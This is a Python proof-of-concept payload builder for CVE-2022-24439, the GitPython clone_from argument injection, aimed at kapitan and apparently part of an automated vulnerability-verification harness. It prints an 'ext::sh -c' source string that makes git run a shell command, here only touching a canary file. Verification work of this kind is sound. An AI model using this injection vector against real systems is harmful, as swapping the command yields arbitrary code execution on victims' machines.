"""PoC payload BUILDER for CVE-2022-24439 against kapitan (GitPython clone_from).

transport=env => this script is a payload builder, NOT a client: it prints the
attacker-controlled dependency `source:` string to stdout and exits. V_dyn places
that output into the app's KAPITAN_DEP_SOURCE env var before launching app.py.
It must not start the app or create the side-effect file itself (that must be the
work of GitPython running the git `ext::` transport).

The exploit string is GitPython's documented argument-injection vector: a URL of
the form `ext::sh -c <cmd>` makes git spawn `<cmd>`. The effect is a single file
in the watched directory, the filesystem witness V_dyn checks.

  --benign : print a harmless local source instead (an empty path), so the benign
             baseline run reaches clone_from with no code execution.
"""
import sys

WATCH = "/tmp/vexds_watch"
CANARY = WATCH + "/vexds_hit_kapitan"

# `ext::sh -c <args>`: git runs `sh -c "<first arg>" <rest>`. A %-encoded space
# keeps the single clone_from argument intact while still giving sh one command.
EXPLOIT = 'ext::sh -c touch% ' + CANARY
BENIGN = "/nonexistent/benign.git"


def main() -> None:
    benign = "--benign" in sys.argv[1:]
    sys.stdout.write(BENIGN if benign else EXPLOIT)
    sys.stdout.flush()


if __name__ == "__main__":
    main()
